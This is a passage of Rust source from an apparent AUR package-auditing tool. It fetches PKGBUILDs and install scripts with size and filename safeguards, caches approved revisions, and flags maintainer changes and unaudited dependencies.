//! AUR RPC v5 client, PKGBUILD fetcher, and local revision audit engine.

use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::io::ErrorKind;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Arc;
use std::time::Duration;

use reqwest::Client;
use serde::{Deserialize, Serialize};
use thiserror::Error;
use tokio::sync::Semaphore;

use crate::config::{ConfigError, CustomRule};
use crate::diff::{DEFAULT_CONTEXT_LINES, ensure_finding_hunks, unified_diff};
use crate::model::{
    AnalyzerKind, AuditMode, AuditReport, Decision, FileAudit, Finding, PackageAudit, RiskBand,
    Severity,
};
use crate::rules::CustomRuleRunner;
use crate::rules::bash_ast::{extract_pkgbuild_install_value, scan_install_script, scan_pkgbuild};
use crate::scoring::{apply_report_score, sort_packages_by_risk};

// Base endpoint for AUR RPC v5 package metadata queries.
const AUR_RPC_INFO_URL: &str = "https://aur.archlinux.org/rpc/v5/info";

// Base cgit URL for fetching raw files from AUR package repositories.
const AUR_CGIT_PLAIN_URL: &str = "https://aur.archlinux.org/cgit/aur.git/plain";

// Default timeout in seconds for AUR network requests.
const AUR_HTTP_TIMEOUT_SECS: u64 = 15;

// Maximum bytes read for a single AUR cgit text file (PKGBUILD or .install).
const MAX_CGIT_RESPONSE_BYTES: usize = 2 * 1024 * 1024;

// Keep in-flight AUR cgit fetches bounded so large updates stay fast without hammering aur.archlinux.org.
const AUR_FETCH_CONCURRENCY: usize = 6;

// User-Agent header sent to AUR endpoints.
const AUR_USER_AGENT: &str = concat!("supply-chain-auditor/", env!("CARGO_PKG_VERSION"));

// Subdirectory under the user's XDG data dir for approved AUR snapshots.
const AUR_CACHE_SUBDIR: &str = "aur-cache";

// Metadata filename stored alongside cached PKGBUILD snapshots.
const CACHE_META_FILE: &str = "metadata.toml";

/// Errors returned while talking to the AUR API or handling responses.
#[derive(Debug, Error)]
pub enum AurError {
    #[error("AUR HTTP request failed: {0}")]
    Http(#[from] reqwest::Error),

    #[error("AUR server returned HTTP {status} for {url}")]
    HttpStatus { url: String, status: u16 },

    #[error("AUR response from {url} exceeded {limit} byte limit")]
    ResponseTooLarge { url: String, limit: usize },

    #[error("Refusing to fetch unsafe AUR filename: {0}")]
    UnsafeFilename(String),

    #[error("AUR RPC error: {0}")]
    Rpc(String),

    #[error("AUR cache I/O error: {0}")]
    Io(#[from] std::io::Error),

    #[error("AUR cache error: {0}")]
    Cache(String),

    #[error("{0}")]
    UnsupportedPlatform(String),

    #[error("AUR tool error: {0}")]
    Command(String),

    #[error("Custom rules error: {0}")]
    Config(#[from] ConfigError),
}

/// Top-level JSON envelope returned by the AUR RPC v5 API.
#[derive(Debug, Clone, PartialEq, Eq, Deserialize)]
pub struct AurRpcResponse {
    pub version: u8,
    #[serde(rename = "type")]
    pub response_type: String,
    pub resultcount: usize,
    #[serde(default)]
    pub results: Vec<AurPackageInfo>,
    pub error: Option<String>,
}

/// Package metadata returned by the AUR RPC v5 endpoint.
#[derive(Debug, Clone, Default, PartialEq, Eq, Deserialize)]
pub struct AurPackageInfo {
    #[serde(rename = "Name")]
    pub name: String,
    // Base repo name in AUR cgit; differs from name for split packages.
    #[serde(rename = "PackageBase")]
    pub package_base: String,
    #[serde(rename = "Version")]
    pub version: String,
    // None when the package is orphaned.
    #[serde(rename = "Maintainer")]
    pub maintainer: Option<String>,
    #[serde(rename = "LastModified")]
    pub last_modified: Option<u64>,
    #[serde(rename = "OutOfDate")]
    pub out_of_date: Option<u64>,
    #[serde(rename = "Depends", default)]
    pub depends: Vec<String>,
    #[serde(rename = "MakeDepends", default)]
    pub make_depends: Vec<String>,
    #[serde(rename = "CheckDepends", default)]
    pub check_depends: Vec<String>,
}

/// Raw .install hook script fetched alongside a PKGBUILD.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AurInstallScript {
    pub filename: String,
    pub content: String,
}

/// Raw source files fetched from an AUR package's cgit repo.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AurFetchedFiles {
    pub pkgbuild: String,
    pub install_script: Option<AurInstallScript>,
}

/// Creates a reusable HTTPS-only HTTP client with no redirects, a timeout, and User-Agent.
pub fn build_aur_client() -> Result<Client, AurError> {
    Ok(Client::builder()
        .user_agent(AUR_USER_AGENT)
        .timeout(Duration::from_secs(AUR_HTTP_TIMEOUT_SECS))
        .https_only(true)
        .redirect(reqwest::redirect::Policy::none())
        .build()?)
}

/// Serializable metadata stored in metadata.toml for each cached AUR package.
#[derive(Debug, Serialize, Deserialize)]
struct CachedAurMeta {
    version: String,
    maintainer: Option<String>,
    install_filename: Option<String>,
}

/// Snapshot of a previously approved AUR revision loaded from local cache.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CachedAurRevision {
    pub version: String,
    pub maintainer: Option<String>,
    pub files: AurFetchedFiles,
}

/// Target AUR package discovered locally or requested by the user.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AurTarget {
    pub name: String,
    pub installed_version: Option<String>,
}

/// Options controlling an AUR audit run.
#[derive(Debug, Clone, Default)]
pub struct AurAuditOptions {
    // Empty means inspect installed pacman -Qm packages.
    pub packages: Vec<String>,
    pub dry_run: bool,
    pub cache_dir: Option<PathBuf>,
    // Optional override; None loads from the default XDG rules.toml.
    pub custom_rules: Option<Vec<CustomRule>>,
}

/// Converts package names into AUR RPC arg[] query pairs, skipping blanks.
fn build_info_query<S: AsRef<str>>(packages: &[S]) -> Vec<(&'static str, &str)> {
    packages
        .iter()
        .map(|name| name.as_ref().trim())
        .filter(|name| !name.is_empty())
        .map(|name| ("arg[]", name))
        .collect()
}

/// Validates an AUR RPC envelope and extracts its package records.
fn extract_rpc_results(payload: AurRpcResponse) -> Result<Vec<AurPackageInfo>, AurError> {
    if payload.response_type == "error" {
        let message = payload
            .error
            .unwrap_or_else(|| "Unknown AUR RPC error".to_string());
        return Err(AurError::Rpc(message));
    }
    Ok(payload.results)
}

/// Fetches AUR RPC v5 metadata for one or more packages in batched requests.
pub async fn fetch_aur_package_info<S: AsRef<str> + Sync>(
    client: &Client,
    packages: &[S],
) -> Result<Vec<AurPackageInfo>, AurError> {
    let query = build_info_query(packages);
    if query.is_empty() {
        return Ok(Vec::new());
    }

    let mut all_results = Vec::with_capacity(query.len());

    // Batch queries to stay well below AUR RPC URL length limits.
    for batch in query.chunks(100) {
        let response = client.get(AUR_RPC_INFO_URL).query(batch).send().await?;
        let status = response.status();
        if !status.is_success() {
            return Err(AurError::HttpStatus {
                url: response.url().to_string(),
                status: status.as_u16(),
            });
        }

        let payload: AurRpcResponse = response.json().await?;
        all_results.extend(extract_rpc_results(payload)?);
    }

    Ok(all_results)
}

/// Allows only single-segment ASCII filenames (`[A-Za-z0-9._+-]`) with no leading dot or `..`.
fn is_safe_cgit_filename(name: &str) -> bool {
    !name.is_empty()
        && !name.starts_with('.')
        && !name.contains("..")
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'+' | b'-'))
}

/// Extracts and safely resolves an install= script filename from raw PKGBUILD text.
pub fn extract_install_script_name(pkgbuild: &str, pkgname: &str, pkgbase: &str) -> Option<String> {
    let resolved = extract_pkgbuild_install_value(pkgbuild, pkgname, pkgbase)?;

    // Skip unresolved shell expressions (e.g., `$custom_var.install` or `$(...)`) to stay zero-execution.
    if resolved.contains('$') {
        return None;
    }

    let cleaned = resolved.strip_prefix("./").unwrap_or(&resolved);
    is_safe_cgit_filename(cleaned).then(|| cleaned.to_string())
}

/// Fast-path check rejecting a `Content-Length` header larger than `limit`.
fn check_declared_content_length(
    declared: Option<u64>,
    limit: usize,
    url: &str,
) -> Result<(), AurError> {
    if let Some(len) = declared
        && len > u64::try_from(limit).unwrap_or(u64::MAX)
    {
        return Err(AurError::ResponseTooLarge {
            url: url.to_string(),
            limit,
        });
    }
    Ok(())
}

/// Appends a response chunk into `buf`, failing if total bytes would exceed `limit`.
fn push_capped_chunk(
    buf: &mut Vec<u8>,
    chunk: &[u8],
    limit: usize,
    url: &str,
) -> Result<(), AurError> {
    if buf.len().saturating_add(chunk.len()) > limit {
        return Err(AurError::ResponseTooLarge {
            url: url.to_string(),
            limit,
        });
    }
    buf.extend_from_slice(chunk);
    Ok(())
}

/// Streams a response body into a UTF-8 String while enforcing a hard `limit` byte cap.
async fn read_response_text_capped(
    mut response: reqwest::Response,
    limit: usize,
) -> Result<String, AurError> {
    let url = response.url().to_string();
    check_declared_content_length(response.content_length(), limit, &url)?;

    // Cap pre-allocation so a small valid header can't trigger an oversized initial Vec.
    let initial_cap = response
        .content_length()
        .and_then(|n| usize::try_from(n).ok())
        .map_or(0, |n| n.min(limit).min(64 * 1024));
    let mut bytes = Vec::with_capacity(initial_cap);

    // Count streamed chunks even when Content-Length is missing or spoofed.
    while let Some(chunk) = response.chunk().await? {
        push_capped_chunk(&mut bytes, &chunk, limit, &url)?;
    }

    // Zero-copy conversion on valid UTF-8; lossy fallback avoids failing on legacy comments.
    Ok(String::from_utf8(bytes)
        .unwrap_or_else(|err| String::from_utf8_lossy(err.as_bytes()).into_owned()))
}

/// Fetches a single raw text file from an AUR package's cgit repository.
async fn fetch_cgit_file(
    client: &Client,
    package_base: &str,
    filename: &str,
) -> Result<String, AurError> {
    if !is_safe_cgit_filename(filename) {
        return Err(AurError::UnsafeFilename(filename.to_string()));
    }

    let url = format!("{AUR_CGIT_PLAIN_URL}/{filename}");
    let response = client
        .get(&url)
        .query(&[("h", package_base)])
        .send()
        .await?;
    let status = response.status();
    if !status.is_success() {
        return Err(AurError::HttpStatus {
            url: response.url().to_string(),
            status: status.as_u16(),
        });
    }

    read_response_text_capped(response, MAX_CGIT_RESPONSE_BYTES).await
}

/// Fetches a package's raw PKGBUILD and optional .install script from AUR cgit.
pub async fn fetch_aur_package_files(
    client: &Client,
    info: &AurPackageInfo,
) -> Result<AurFetchedFiles, AurError> {
    let pkgbuild = fetch_cgit_file(client, &info.package_base, "PKGBUILD").await?;

    let install_script = if let Some(filename) =
        extract_install_script_name(&pkgbuild, &info.name, &info.package_base)
    {
        match fetch_cgit_file(client, &info.package_base, &filename).await {
            Ok(content) => Some(AurInstallScript { filename, content }),
            // Some PKGBUILDs generate their install script during build rather than committing it.
            Err(AurError::HttpStatus { status: 404, .. }) => None,
            Err(err) => return Err(err),
        }
    } else {
        None
    };

    Ok(AurFetchedFiles {
        pkgbuild,
        install_script,
    })
}

/// Groups resolved AUR package metadata by shared `package_base` repo name.
fn group_infos_by_package_base<'a>(
    targets: &[AurTarget],
    info_by_name: &'a BTreeMap<String, AurPackageInfo>,
) -> BTreeMap<&'a str, Vec<&'a AurPackageInfo>> {
    let mut groups: BTreeMap<&'a str, Vec<&'a AurPackageInfo>> = BTreeMap::new();
    for target in targets {
        if let Some(info) = info_by_name.get(&target.name) {
            groups
                .entry(info.package_base.as_str())
                .or_default()
                .push(info)
        }
    }
    groups
}

/// Fetches PKGBUILD once for a `package_base` and deduplicates any shared `.install` scripts.
async fn fetch_package_base_files_with<F, Fut>(
    package_base: &str,
    members: &[&AurPackageInfo],
    mut fetch_file: F,
) -> Result<BTreeMap<String, AurFetchedFiles>, AurError>
where
    F: FnMut(String, String) -> Fut,
    Fut: Future<Output = Result<String, AurError>>,
{
    if members.is_empty() {
        return Ok(BTreeMap::new());
    }

    let pkgbuild = fetch_file(package_base.to_string(), "PKGBUILD".to_string()).await?;

    // Split packages always share one PKGBUILD, though individual `package_<name>()`
    // functions can still point at different `.install` scripts... caching by filename
    // deduplicates shared hooks (and 404 misses) without mixing up per-package overrides.
    let mut install_cache: BTreeMap<String, Option<String>> = BTreeMap::new();
    let mut pending: Vec<(String, Option<AurInstallScript>)> = Vec::with_capacity(members.len());

    for info in members {
        let install_script = if let Some(filename) =
            extract_install_script_name(&pkgbuild, &info.name, package_base)
        {
            let cached_content = if let Some(existing) = install_cache.get(&filename) {
                existing.clone()
            } else {
                let fetched = match fetch_file(package_base.to_string(), filename.clone()).await {
                    Ok(content) => Some(content),
                    // Some PKGBUILDs generate their install script during build rather than committing it.
                    Err(AurError::HttpStatus { status: 404, .. }) => None,
                    Err(err) => return Err(err),
                };
                install_cache.insert(filename.clone(), fetched.clone());
                fetched
            };

            cached_content.map(|content| AurInstallScript { filename, content })
        } else {
            None
        };

        pending.push((info.name.clone(), install_script));
    }

    let mut results = BTreeMap::new();
    // Move `pkgbuild` into the last (or only) member so single-package bases skip cloning it.
    let last = pending.pop();
    for (name, install_script) in pending {
        results.insert(
            name,
            AurFetchedFiles {
                pkgbuild: pkgbuild.clone(),
                install_script,
            },
        );
    }
    if let Some((name, install_script)) = last {
        results.insert(
            name,
            AurFetchedFiles {
                pkgbuild,
                install_script,
            },
        );
    }

    Ok(results)
}

/// Incremental progress update emitted as each unique AUR `package_base` finishes fetching.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct AurFetchProgress {
    pub completed: usize,
    pub total: usize,
    pub package_base: String,
}

/// Fetches all grouped `package_base` repos concurrently up to `max_concurrency` in-flight tasks.
async fn fetch_package_bases_concurrent_with<F, Fut, P>(
    groups: Vec<(String, Vec<AurPackageInfo>)>,
    max_concurrency: usize,
    fetch_file: F,
    mut on_progress: P,
) -> Result<BTreeMap<String, AurFetchedFiles>, AurError>
where
    F: Fn(String, String) -> Fut + Send + Sync + 'static,
    Fut: Future<Output = Result<String, AurError>> + Send + 'static,
    P: FnMut(AurFetchProgress),
{
    let total = groups.len();
    if total == 0 {
        return Ok(BTreeMap::new());
    }

    let semaphore = Arc::new(Semaphore::new(max_concurrency.max(1)));
    let fetch_file = Arc::new(fetch_file);
    let mut join_set = tokio::task::JoinSet::new();

    for (package_base, members) in groups {
        let sem = Arc::clone(&semaphore);
        let fetch = Arc::clone(&fetch_file);
        join_set.spawn(async move {
            // Hold the permit across both PKGBUILD and any `.install` fetch so total
            // active network workers never exceed `max_concurrency`.
            let _permit = sem.acquire_owned().await.map_err(|_| {
                AurError::Command("AUR fetch semaphore closed unexpectedly".to_string())
            })?;
            let member_refs: Vec<&AurPackageInfo> = members.iter().collect();
            let files =
                fetch_package_base_files_with(&package_base, &member_refs, |base, filename| {
                    fetch(base, filename)
                })
                .await?;
            Ok::<(String, BTreeMap<String, AurFetchedFiles>), AurError>((package_base, files))
        });
    }

    let mut fetched_by_name = BTreeMap::new();
    let mut completed = 0usize;

    while let Some(joined) = join_set.join_next().await {
        let outcome =
            joined.map_err(|err| AurError::Command(format!("AUR fetch worker panicked: {err}")))?;
        match outcome {
            Ok((package_base, base_files)) => {
                fetched_by_name.extend(base_files);
                completed += 1;
                on_progress(AurFetchProgress {
                    completed,
                    total,
                    package_base,
                });
            }
            Err(err) => {
                // Cancel remaining in-flight fetches right away instead of waiting out slow peers...
                join_set.abort_all();
                return Err(err);
            }
        }
    }

    Ok(fetched_by_name)
}

/// Resolves the default XDG data path for cached AUR revisions.
pub fn default_aur_cache_dir() -> Option<PathBuf> {
    crate::config::default_data_dir().map(|dir| dir.join(AUR_CACHE_SUBDIR))
}

/// Ensures a cache folder or filename is a single safe path segment.
fn is_safe_cache_segment(name: &str) -> bool {
    name != "." && is_safe_cgit_filename(name)
}

/// Resolves and validates the cache subdirectory for a single AUR package_base.
fn package_cache_dir(cache_root: &Path, package_base: &str) -> Result<PathBuf, AurError> {
    if !is_safe_cache_segment(package_base) {
        return Err(AurError::Cache(format!(
            "Unsafe AUR package_base for cache path: {package_base}"
        )));
    }
    Ok(cache_root.join(package_base))
}

/// Loads the last-approved revision for package_base from disk, or None if uncached.
pub fn load_cached_revision(
    cache_root: &Path,
    package_base: &str,
) -> Result<Option<CachedAurRevision>, AurError> {
    let pkg_dir = package_cache_dir(cache_root, package_base)?;

    let meta_raw = match fs::read_to_string(pkg_dir.join(CACHE_META_FILE)) {
        Ok(content) => content,
        Err(err) if err.kind() == ErrorKind::NotFound => return Ok(None),
        Err(err) => return Err(AurError::Io(err)),
    };

    let pkgbuild = match fs::read_to_string(pkg_dir.join("PKGBUILD")) {
        Ok(content) => content,
        Err(err) if err.kind() == ErrorKind::NotFound => return Ok(None),
        Err(err) => return Err(AurError::Io(err)),
    };

    let meta: CachedAurMeta =
        toml::from_str(&meta_raw).map_err(|err| AurError::Cache(err.to_string()))?;

    let install_script = if let Some(filename) = meta.install_filename {
        if !is_safe_cache_segment(&filename) {
            return Err(AurError::Cache(format!(
                "Unsafe cached install filename: {filename}"
            )));
        }
        match fs::read_to_string(pkg_dir.join(&filename)) {
            Ok(content) => Some(AurInstallScript { filename, content }),
            Err(err) if err.kind() == ErrorKind::NotFound => None,
            Err(err) => return Err(AurError::Io(err)),
        }
    } else {
        None
    };

    Ok(Some(CachedAurRevision {
        version: meta.version,
        maintainer: meta.maintainer,
        files: AurFetchedFiles {
            pkgbuild,
            install_script,
        },
    }))
}

/// Saves an approved AUR package revision into the local cache directory.
pub fn save_cached_revision(
    cache_root: &Path,
    package_base: &str,
    revision: &CachedAurRevision,
) -> Result<(), AurError> {
    let pkg_dir = package_cache_dir(cache_root, package_base)?;

    // Validate script path and serialize metadata before creating or removing any files.
    let install_filename = if let Some(script) = &revision.files.install_script {
        if !is_safe_cache_segment(&script.filename) {
            return Err(AurError::Cache(format!(
                "Unsafe install filename for cache: {}",
                script.filename
            )));
        }
        Some(script.filename.clone())
    } else {
        None
    };

    let meta = CachedAurMeta {
        version: revision.version.clone(),
        maintainer: revision.maintainer.clone(),
        install_filename: install_filename.clone(),
    };
    let meta_toml =
        toml::to_string_pretty(&meta).map_err(|err| AurError::Cache(err.to_string()))?;

    let old_install_filename = fs::read_to_string(pkg_dir.join(CACHE_META_FILE))
        .ok()
        .and_then(|raw| toml::from_str::<CachedAurMeta>(&raw).ok())
        .and_then(|old_meta| old_meta.install_filename);

    fs::create_dir_all(&pkg_dir)?;

    if let Some(script) = &revision.files.install_script {
        crate::config::write_file_atomic(
            &pkg_dir.join(&script.filename),
            script.content.as_bytes(),
        )?;
    }
    crate::config::write_file_atomic(
        &pkg_dir.join("PKGBUILD"),
        revision.files.pkgbuild.as_bytes(),
    )?;
    crate::config::write_file_atomic(&pkg_dir.join(CACHE_META_FILE), meta_toml.as_bytes())?;

    // Remove a stale `.install` file only after the new metadata commits.
    if let Some(old_filename) = old_install_filename
        && install_filename.as_deref() != Some(old_filename.as_str())
        && is_safe_cache_segment(&old_filename)
    {
        let _ = fs::remove_file(pkg_dir.join(old_filename));
    }

    Ok(())
}

/// Parsed # Maintainer: header and its 1-based line in a PKGBUILD.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct MaintainerHeader<'a> {
    line: u32,
    value: &'a str,
}

/// Extracts the first non-empty # Maintainer: header from a PKGBUILD.
fn extract_maintainer_header(pkgbuild: &str) -> Option<MaintainerHeader<'_>> {
    for (idx, raw_line) in pkgbuild.lines().enumerate() {
        let trimmed = raw_line.trim_start();
        let Some(comment) = trimmed.strip_prefix('#') else {
            continue;
        };

        let Some((prefix, rest)) = comment.trim_start().split_once(':') else {
            continue;
        };
        // Match the header label case-insensitively without allocating a lowercase copy.
        if !prefix.trim().eq_ignore_ascii_case("maintainer") {
            continue;
        }

        let value = rest.trim();
        if !value.is_empty() {
            let line = idx.checked_add(1).and_then(|n| u32::try_from(n).ok())?;
            return Some(MaintainerHeader { line, value });
        }
    }

    None
}

/// Emits R-AUR02 when the # Maintainer: header or AUR handle changed since last approval.
pub fn detect_maintainer_change(
    cached: Option<&CachedAurRevision>,
    new_pkgbuild: &str,
    current_maintainer: Option<&str>,
) -> Option<Finding> {
    let prev = cached?;

    let old_header = extract_maintainer_header(&prev.files.pkgbuild);
    let new_header = extract_maintainer_header(new_pkgbuild);

    // Primary check: compare `# Maintainer:` headers written inside the PKGBUILD.
    match (old_header, new_header) {
        (Some(old), Some(new)) if old.value != new.value => {
            return Some(Finding {
                rule_id: "R-AUR02".to_string(),
                severity: Severity::Warn,
                analyzer: AnalyzerKind::Metadata,
                line: Some(new.line),
                message: format!(
                    "PKGBUILD maintainer header changed: '{}' -> '{}'",
                    old.value, new.value
                ),
            });
        }
        (Some(old), None) => {
            return Some(Finding {
                rule_id: "R-AUR02".to_string(),
                severity: Severity::Warn,
                analyzer: AnalyzerKind::Metadata,
                line: Some(1),
                message: format!(
                    "PKGBUILD maintainer header '{}' was removed in this revision",
                    old.value
                ),
            });
        }
        (None, Some(new)) => {
            return Some(Finding {
                rule_id: "R-AUR02".to_string(),
                severity: Severity::Warn,
                analyzer: AnalyzerKind::Metadata,
                line: Some(new.line),
                message: format!("PKGBUILD added a new maintainer header: '{}'", new.value),
            });
        }
        _ => {}
    }

    // Secondary check: catch AUR account handoffs even if the PKGBUILD header stayed unchanged.
    let prev_handle = prev.maintainer.as_deref();
    if prev_handle != current_maintainer {
        let line = Some(new_header.map_or(1, |header| header.line));
        return Some(Finding {
            rule_id: "R-AUR02".to_string(),
            severity: Severity::Warn,
            analyzer: AnalyzerKind::Metadata,
            line,
            message: format!(
                "AUR package maintainer changed: '{}' -> '{}'",
                prev_handle.unwrap_or("orphaned"),
                current_maintainer.unwrap_or("orphaned")
            ),
        });
    }

    None
}

/// Builds a FileAudit by diffing optional cached text against new text and keeping findings visible.
fn build_aur_file_audit(
    path: String,
    old_source: Option<&str>,
    new_source: &str,
    findings: Vec<Finding>,
) -> FileAudit {
    let is_new = old_source.is_none();
    let mut hunks = unified_diff(old_source, new_source, DEFAULT_CONTEXT_LINES);
    ensure_finding_hunks(&mut hunks, new_source, &findings, DEFAULT_CONTEXT_LINES);

    FileAudit {
        path,
        is_new,
        analyzer: AnalyzerKind::TreeSitterBash,
        hunks,
        findings,
    }
}

/// Generates FileAudit entries for a package's PKGBUILD and optional .install script.
pub fn build_aur_file_audits(
    cached: Option<&CachedAurRevision>,
    fetched: &AurFetchedFiles,
    pkgbuild_findings: Vec<Finding>,
    install_findings: Vec<Finding>,
) -> Vec<FileAudit> {
    let mut files = Vec::with_capacity(if fetched.install_script.is_some() {
        2
    } else {
        1
    });

    let old_pkgbuild = cached.map(|rev| rev.files.pkgbuild.as_str());
    files.push(build_aur_file_audit(
        "PKGBUILD".to_string(),
        old_pkgbuild,
        &fetched.pkgbuild,
        pkgbuild_findings,
    ));

    if let Some(new_install) = &fetched.install_script {
        // Only diff against a cached install script when the script filename matches.
        let old_install = cached
            .and_then(|rev| rev.files.install_script.as_ref())
            .filter(|old| old.filename == new_install.filename)
            .map(|old| old.content.as_str());

        files.push(build_aur_file_audit(
            new_install.filename.clone(),
            old_install,
            &new_install.content,
            install_findings,
        ));
    }

    files
}

/// True when /etc/os-release identifies Arch Linux or an Arch derivative.
pub fn is_arch_os_release(content: &str) -> bool {
    for raw_line in content.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some((key, value)) = line.split_once('=') else {
            continue;
        };
        let cleaned = value.trim().trim_matches(|c| c == '"' || c == '\'');
        if key == "ID" && cleaned.eq_ignore_ascii_case("arch") {
            return true;
        }
        if key == "ID_LIKE"
            && cleaned
                .split_whitespace()
                .any(|token| token.eq_ignore_ascii_case("arch"))
        {
            return true;
        }
    }
    false
}

/// Verifies the host runs an Arch-based Linux environment with pacman available.
pub fn ensure_arch_environment() -> Result<(), AurError> {
    if !cfg!(target_os = "linux") {
        return Err(AurError::UnsupportedPlatform(
            "AUR auditing requires Arch Linux (or an Arch-based distro with `pacman`). \
             Use `audit cargo` on this OS, or preview AUR mode with `--demo aur`."
                .to_string(),
        ));
    }

    match Command::new("pacman").arg("--version").output() {
        Ok(output) if output.status.success() => Ok(()),
        Ok(_) => Err(AurError::UnsupportedPlatform(
            "Found `pacman`, but it did not respond normally. \
             AUR auditing requires a working Arch-based environment (or try `--demo aur`)."
                .to_string(),
        )),
        Err(err) if err.kind() == ErrorKind::NotFound => {
            let is_arch = fs::read_to_string("/etc/os-release")
                .map(|content| is_arch_os_release(&content))
                .unwrap_or(false);
            let message = if is_arch {
                "Arch Linux was detected, but `pacman` was not found in PATH."
            } else {
                "AUR auditing requires Arch Linux (or an Arch-based distro with `pacman`). \
                 Run `audit cargo` on this system, or preview AUR mode with `--demo aur`."
            };
            Err(AurError::UnsupportedPlatform(message.to_string()))
        }
        Err(err) => Err(AurError::Command(format!(
            "Failed to invoke `pacman --version`: {err}"
        ))),
    }
}

/// Parses pacman -Qm output lines (<pkgname> <version>) into AurTarget entries.
pub fn parse_pacman_qm_output(stdout: &str) -> Vec<AurTarget> {
    stdout
        .lines()
        .filter_map(|line| {
            let mut parts = line.split_whitespace();
            let name = parts.next()?;
            let installed_version = parts.next().map(ToString::to_string);
            Some(AurTarget {
                name: name.to_string(),
                installed_version,
            })
        })
        .collect()
}

/// Runs pacman -Qm to list installed foreign (AUR) packages and versions.
pub fn list_installed_aur_packages() -> Result<Vec<AurTarget>, AurError> {
    ensure_arch_environment()?;

    let output = Command::new("pacman")
        .arg("-Qm")
        .output()
        .map_err(|err| AurError::Command(format!("Failed to execute `pacman -Qm`: {err}")))?;

    let stdout = String::from_utf8_lossy(&output.stdout);
    let stderr = String::from_utf8_lossy(&output.stderr);

    if !output.status.success() {
        // `pacman -Qm` exits with status 1 and empty output when no foreign packages exist.
        if stdout.trim().is_empty() && stderr.trim().is_empty() {
            return Ok(Vec::new());
        }
        return Err(AurError::Command(format!(
            "'pacman -Qm' failed: {}",
            stderr.trim()
        )));
    }

    Ok(parse_pacman_qm_output(&stdout))
}

/// Merges optional requested package names with installed pacman -Qm versions.
fn merge_requested_targets<S: AsRef<str>>(
    requested: &[S],
    installed: Vec<AurTarget>,
) -> Vec<AurTarget> {
    let cleaned: Vec<&str> = requested
        .iter()
        .map(|name| name.as_ref().trim())
        .filter(|name| !name.is_empty())
        .collect();

    if cleaned.is_empty() {
        return installed;
    }

    let installed_versions: BTreeMap<String, String> = installed
        .into_iter()
        .filter_map(|target| target.installed_version.map(|ver| (target.name, ver)))
        .collect();

    let mut targets = Vec::with_capacity(cleaned.len());
    let mut seen: BTreeSet<&str> = BTreeSet::new();
    for name in cleaned {
        if !seen.insert(name) {
            continue;
        }
        targets.push(AurTarget {
            name: name.to_string(),
            installed_version: installed_versions.get(name).cloned(),
        });
    }

    targets
}

/// Discovers AUR packages from explicit names or installed pacman -Qm entries.
pub fn resolve_aur_targets<S: AsRef<str>>(requested: &[S]) -> Result<Vec<AurTarget>, AurError> {
    let installed = list_installed_aur_packages()?;
    Ok(merge_requested_targets(requested, installed))
}

/// Offloads synchronous `pacman -Qm` discovery into Tokio's blocking pool.
async fn resolve_aur_targets_async(requested: Vec<String>) -> Result<Vec<AurTarget>, AurError> {
    tokio::task::spawn_blocking(move || resolve_aur_targets(&requested))
        .await
        .map_err(|err| AurError::Command(format!("AUR target discovery task failed: {err}")))?
}

/// Strips Arch version constraints (`>=`, `<=`, `=`, `<`, `>`) from a dependency spec.
fn strip_dep_version(spec: &str) -> &str {
    spec.split(['<', '>', '=', ':'])
        .next()
        .map_or("", str::trim)
}

/// Collects unique dependency names from audited packages that are outside the current batch.
fn collect_unaudited_dependency_candidates<'a>(
    infos: impl IntoIterator<Item = &'a AurPackageInfo>,
    audited_names: &BTreeSet<&str>,
) -> Vec<&'a str> {
    let mut seen: BTreeSet<&'a str> = BTreeSet::new();
    let mut candidates = Vec::new();

    for info in infos {
        for raw_dep in info
            .depends
            .iter()
            .chain(&info.make_depends)
            .chain(&info.check_depends)
        {
            let name = strip_dep_version(raw_dep);
            if !name.is_empty()
                && name != info.name
                && !audited_names.contains(name)
                && seen.insert(name)
            {
                candidates.push(name);
            }
        }
    }

    candidates
}

/// Locates the 1-based line declaring a dependency array (e.g. `makedepends=`) in a PKGBUILD.
fn find_dep_array_line(pkgbuild: &str, field_name: &str) -> u32 {
    for (idx, raw_line) in pkgbuild.lines().enumerate() {
        let trimmed = raw_line.trim_start();
        let Some(rest) = trimmed.strip_prefix(field_name) else {
            continue;
        };
        let after_arch = rest.strip_prefix('_').map_or(rest, |s| {
            s.trim_start_matches(|c: char| c.is_ascii_alphanumeric() || c == '_')
        });
        let after_ws = after_arch.trim_start();
        if (after_ws.starts_with('=') || after_ws.starts_with("+="))
            && let Some(line) = idx.checked_add(1).and_then(|n| u32::try_from(n).ok())
        {
            return line;
        }
    }
    1
}

/// Emits `R-AUR05` warnings for AUR transitive dependencies not audited in the current batch.
pub fn detect_unaudited_aur_deps(
    info: &AurPackageInfo,
    pkgbuild: &str,
    audited_names: &BTreeSet<&str>,
    known_aur_deps: &BTreeSet<&str>,
) -> Vec<Finding> {
    let mut findings = Vec::new();
    let mut seen: BTreeSet<&str> = BTreeSet::new();

    let groups = [
        ("depends", info.depends.as_slice()),
        ("makedepends", info.make_depends.as_slice()),
        ("checkdepends", info.check_depends.as_slice()),
    ];

    for (field_name, specs) in groups {
        for raw_dep in specs {
            let dep_name = strip_dep_version(raw_dep);
            if dep_name.is_empty()
                || dep_name == info.name
                || audited_names.contains(dep_name)
                || !known_aur_deps.contains(dep_name)
                || !seen.insert(dep_name)
            {
                continue;
            }

            findings.push(Finding {
                rule_id: "R-AUR05".to_string(),
                severity: Severity::Warn,
                analyzer: AnalyzerKind::Metadata,
                line: Some(find_dep_array_line(pkgbuild, field_name)),
                message: format!(
                    "Unaudited AUR transitive dependency `{dep_name}` via `{field_name}`; audit it before approving"
                ),
            });
        }
    }

    findings
}

/// Audits a single AUR package's fetched files against an optional cached revision.
pub fn audit_aur_package(
    target: &AurTarget,
    info: &AurPackageInfo,
    cached: Option<&CachedAurRevision>,
    fetched: &AurFetchedFiles,
    custom_rules: &CustomRuleRunner,
) -> PackageAudit {
    let empty = BTreeSet::new();
    audit_aur_package_with_deps(target, info, cached, fetched, custom_rules, &empty, &empty)
}

/// Audits a single AUR package, flagging any unaudited AUR transitive dependencies.
